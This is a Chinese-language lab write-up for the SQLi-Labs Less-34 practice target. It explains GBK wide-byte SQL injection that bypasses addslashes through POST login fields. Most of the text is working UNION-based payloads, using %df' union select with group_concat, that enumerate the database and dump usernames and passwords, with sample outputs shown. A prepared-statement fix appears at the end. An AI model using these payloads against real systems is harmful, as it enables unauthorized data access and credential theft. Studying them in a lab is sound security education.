# SQLi-Labs Less-34 宽字节注入（POST） 通关笔记

> L34 把宽字节注入搬到了 POST 表单。
>
> **而且这一关有个坑：查询的是 2 列，不是 3 列。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-34 (Bypass addslashes - POST) |
| 地址 | `http://localhost/sqli-labs/Less-34/` |
| 传参 | POST（`uname` / `passwd`） |
| 防护 | `addslashes` + GBK |
| 查询列数 | **2 列**（username, password） |

---

## 二、后台代码

```php
$uname1 = $_POST['uname'];
$uname  = addslashes($uname1);
$passwd = addslashes($_POST['passwd']);

mysqli_query($con1, "SET NAMES gbk");

$sql = "SELECT username, password FROM users
        WHERE username='$uname' and password='$passwd' LIMIT 0,1";
```

**注意 SELECT 的是 `username, password` —— 只有 2 列。**

---

## 三、我的解题步骤

### 步骤 1：先确认 2 列

**用 `union select 1,2`：**

```
uname=-1%df' union select 1,2 -- 
passwd=x
```

**页面会显示 `1` 和 `2`。**

**如果写 3 列会报错：**

```
The used SELECT statements have a different number of columns
```

### 步骤 2：标记值验证

```
uname=-1%df' union select 1,0x41424344 -- 
passwd=x
```

**实测：**

```
Your Login name:1
Your Password:ABCD
```

**宽字节注入了。**

### 步骤 3：爆库

```
uname=-1%df' union select database(),version() -- 
passwd=x
```

**实测：**

```
Your Login name:security
Your Password:5.7.26
```

### 步骤 4：爆表

```
uname=-1%df' union select 1,group_concat(table_name)
from information_schema.tables where table_schema=database() -- 
passwd=x
```

**实测：**

```
Your Login name:1
Your Password:emails,referers,uagents,users
```

### 步骤 5：爆字段（用十六进制）

```
uname=-1%df' union select 1,group_concat(column_name)
from information_schema.columns where table_name=0x7573657273 -- 
passwd=x
```

> `0x7573657273` = `users`，避开引号转义

### 步骤 6：爆数据

```
uname=-1%df' union select 1,group_concat(username,0x3a,password) from users -- 
passwd=x
```

---

## 四、原理分析

### 4.1 POST 里的 `%df` 怎么发

**`%df` 是 URL 编码，在 POST body 里同样有效。**

**Burp 里直接写：**

```
uname=-1%df' union select 1,2 -- 
```

**或者写原始字节（0xDF）。**

### 4.2 为什么 2 列

```sql
SELECT username, password FROM users WHERE ...
```

**只查两个字段，所以 union 也要 2 列。**

**这是"列数不匹配"的典型报错点：**

```
The used SELECT statements have a different number of columns
```

### 4.3 和 L33 的对比

| | L33 | **L34** |
| --- | --- | --- |
| 传参 | GET | **POST** |
| 列数 | 3（`SELECT *`） | **2** |
| 原理 | 宽字节 | 宽字节 |

**只差"传参方式"和"列数"。**

---

## 五、踩坑

### 坑 1：用了 3 列

**会报列数不匹配。**

**L34 的查询是 `SELECT username, password` → 2 列。**

### 坑 2：`%df` 在 POST 里忘了编码

**在 Burp 里可以直接写 `%df`，PHP 会解码。**

### 坑 3：引号被转义

**`table_name='users'` 的引号会被加 `\`。**

**用 `0x7573657273`。**

### 坑 4：以为 POST 就不用宽字节了

**`addslashes` 对 POST 一样生效，GBK 一样有问题。**

---

## 六、防御

```php
$link->set_charset('utf8mb4');
$stmt = $mysqli->prepare("SELECT username, password FROM users
                          WHERE username=? AND password=? LIMIT 0,1");
$stmt->bind_param('ss', $uname, $passwd);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 传参 | POST |
| 列数 | **2** |
| payload | `uname=-1%df' union select 1,2 -- ` |
| 结果 | `security` + 全表数据 |

**一句话**：

> **L34 是 POST 版的宽字节——记住它只查 2 列。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
